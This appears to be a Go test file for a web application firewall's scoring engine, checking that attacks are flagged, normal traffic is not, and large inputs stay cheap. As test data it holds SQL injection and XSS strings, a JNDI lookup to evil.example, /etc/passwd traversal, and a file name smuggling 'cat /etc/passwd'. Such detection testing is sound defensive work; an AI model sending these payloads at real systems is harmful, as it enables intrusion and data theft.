package backstop

import (
	"net/http"
	"net/http/httptest"
	"net/url"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"

	"openwaf/internal/request"
)

var shared = sync.OnceValue(func() *Backstop {
	b, err := New()
	if err != nil {
		panic(err)
	}
	return b
})

func check(r *http.Request) Result {
	return shared().Check(r, request.Parse(r, 1<<20), "192.0.2.1", nil)
}

func req(method, target, contentType, body string, hdr ...string) *http.Request {
	r := httptest.NewRequest(method, target, strings.NewReader(body))
	if body == "" {
		r.Body, r.ContentLength = http.NoBody, 0
	}
	r.Header.Set("User-Agent", "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/143.0 Safari/537.36")
	r.Header.Set("Accept", "text/html,application/json")
	r.Header.Set("Cookie", `theme=dark; consent={"ads":false}; sid=9f86d081884c7d659a2feaa0c55ad015`)
	if contentType != "" {
		r.Header.Set("Content-Type", contentType)
	}
	for i := 0; i+1 < len(hdr); i += 2 {
		r.Header.Set(hdr[i], hdr[i+1])
	}
	return r
}

func form(kv ...string) *http.Request {
	v := url.Values{}
	for i := 0; i+1 < len(kv); i += 2 {
		v.Set(kv[i], kv[i+1])
	}
	return req("POST", "/comments", "application/x-www-form-urlencoded", v.Encode())
}

const (
	sqli = "1' OR '1'='1' -- "
	xss  = "<script>alert(1)</script>"
	jndi = "${jndi:ldap://evil.example/a}"
)

func TestAttacksScoreWhereverTheyAre(t *testing.T) {
	for name, r := range map[string]*http.Request{
		"query":            req("GET", "/search?q="+url.QueryEscape(sqli), "", ""),
		"form":             form("text", xss),
		"json":             req("POST", "/api", "application/json", `{"a":[{"q":"`+sqli+`"}]}`),
		"query name":       req("GET", "/search?"+url.QueryEscape(xss)+"=1", "", ""),
		"json key":         req("POST", "/api", "application/json", `{"<script>alert(1)</script>":1}`),
		"path":             req("GET", "/files/..%2f..%2f..%2fetc%2fpasswd", "", ""),
		"header":           req("GET", "/", "", "", "X-Api-Version", jndi),
		"user agent":       req("GET", "/", "", "", "User-Agent", jndi),
		"cookie":           req("GET", "/", "", "", "Cookie", "a=1; b="+jndi),
		"plain text body":  req("POST", "/api", "text/plain", xss),
		"xml text":         req("POST", "/soap", "application/xml", `<o><n>`+"<![CDATA["+xss+"]]>"+`</n></o>`),
		"xml attribute":    req("POST", "/soap", "text/xml", `<o n="1' OR '1'='1' -- "/>`),
		"broken xml":       req("POST", "/soap", "text/xml", `<o><`+xss),
		"undeclared body":  req("POST", "/api", "", xss),
		"broken json body": req("POST", "/api", "application/json", `"x" `+xss),
		"file name":        req("POST", "/up", "multipart/form-data; boundary=x", "--x\r\nContent-Disposition: form-data; name=\"f\"; filename=\"a;cat /etc/passwd\"\r\n\r\nhi\r\n--x--\r\n"),
	} {
		if res := check(r); res.Points < 5 || len(res.Rules) == 0 {
			t.Errorf("%s: %+v", name, res)
		}
	}
}

func TestNormalUseDoesNotScore(t *testing.T) {
	for name, r := range map[string]*http.Request{
		"search":  req("GET", "/search?q=red+shoes&page=2", "", ""),
		"login":   form("email", "jo@example.com", "password", "correct horse battery"),
		"update":  req("PUT", "/api/items/4", "application/json", `{"name":"Lamp","qty":3}`),
		"by ip":   req("GET", "http://192.0.2.8/", "", ""),
		"comment": form("text", strings.Repeat("It's great -- we'd buy it again! ", 200)),
		"xml":     req("POST", "/soap", "application/xml", `<?xml version="1.0"?><order><id>4</id></order>`),
		"image":   req("POST", "/up", "image/png", "\x89PNG\r\n\x1a\n\x00\x00<\xff\xfe'"),
	} {
		if res := check(r); res.Points != 0 || len(res.Rules) != 0 {
			t.Errorf("%s: %+v", name, res)
		}
	}
}

func TestPaddingDoesNotHideAnAttack(t *testing.T) {
	pad := strings.Repeat("ordinary words and ", 6000)
	for name, text := range map[string]string{"front": xss + pad, "back": pad + xss, "middle": pad + xss + pad} {
		if res := check(form("text", text)); res.Points < 5 || !res.Partial {
			t.Errorf("%s: %+v", name, res)
		}
	}
	if res := check(form("text", "short")); res.Partial {
		t.Error("a short value is checked whole")
	}
}

// Nobody should be able to tie up the server with a few big requests.
func TestLargeInputIsCheap(t *testing.T) {
	const mb = 1 << 20
	many := strings.Repeat("f=it's+<b>+ok&", 512)
	for name, r := range map[string]*http.Request{
		"long text":       form("text", strings.Repeat("0123456789abcde ", mb/16)),
		"all risky":       form("text", strings.Repeat("'<;", mb/9)),
		"long query":      req("GET", "/?q="+strings.Repeat("'a+", 20_000), "", ""),
		"many fields":     req("POST", "/", "application/x-www-form-urlencoded", many),
		"long path":       req("GET", "/"+strings.Repeat("a'b/", 15_000), "", ""),
		"long header":     req("GET", "/", "", "", "X-A", strings.Repeat("';<a ", 12_000)),
		"many cookies":    req("GET", "/", "", "", "Cookie", strings.Repeat("a='<;b=${x}; ", 4_000)),
		"many long names": req("POST", "/", "application/json", `{"a`+strings.Repeat("[bcdefgh]", 3000)+`":[`+strings.Repeat(`"a b",`, 512)+`"x"]}`),
		"long body name":  req("POST", "/", "application/x-www-form-urlencoded", strings.Repeat("'<a", mb/4)+"=1"),
	} {
		in := request.Parse(r, mb)
		best := time.Hour // on a busy machine one try says little
		for range 5 {
			start := time.Now()
			shared().Check(r, in, "192.0.2.1", nil)
			best = min(best, time.Since(start))
		}
		if best > 100*time.Millisecond*slowdown {
			t.Errorf("%s took %v", name, best)
		}
	}
}

func TestSkippedRulesDoNotCount(t *testing.T) {
	r := form("text", xss)
	if res := shared().Check(r, request.Parse(r, 1<<20), "192.0.2.1", func(int) bool { return true }); res.Points != 0 || len(res.Rules) != 0 {
		t.Errorf("%+v", res)
	}
}

func TestConcurrent(t *testing.T) {
	var wg sync.WaitGroup
	for range 32 {
		wg.Go(func() {
			for range 5 {
				if check(form("text", xss)).Points < 5 {
					t.Error("missed")
				}
			}
		})
	}
	wg.Wait()
}

func bench(b *testing.B, r *http.Request) {
	in := request.Parse(r, 1<<20)
	b.ReportAllocs()
	for b.Loop() {
		shared().Check(r, in, "192.0.2.1", nil)
	}
}

func BenchmarkPage(b *testing.B) { bench(b, req("GET", "/product/1841?page=2", "", "")) }
func BenchmarkComment1KB(b *testing.B) {
	bench(b, form("text", strings.Repeat("It's an ordinary comment, really. ", 30)))
}
func BenchmarkWorstCase(b *testing.B) { bench(b, form("text", strings.Repeat("'<;", 300_000))) }

func TestJudgeAnswersForEachValue(t *testing.T) {
	values := []string{"fine (thanks)", "<script>alert(1)</script>", "Smith & Sons", "1 UNION SELECT password FROM users WHERE id=1", "../../../../etc/passwd", ""}
	got := shared().Judge(values, nil)
	for i, bad := range []bool{false, true, false, true, true, false} {
		if (got[i].Points >= 5) != bad {
			t.Errorf("%q: %+v", values[i], got[i])
		}
		// Company must not matter.
		if alone := shared().Judge(values[i:i+1], nil)[0]; !slices.Equal(alone.Rules, got[i].Rules) || alone.Points != got[i].Points {
			t.Errorf("%q: alone %+v, among others %+v", values[i], alone, got[i])
		}
	}
	first := got[1].Rules[0]
	if again := shared().Judge(values, func(rule int) bool { return rule == first })[1]; slices.Contains(again.Rules, first) || again.Points >= got[1].Points {
		t.Errorf("skipped rule %d still counts: %+v", first, again)
	}
}
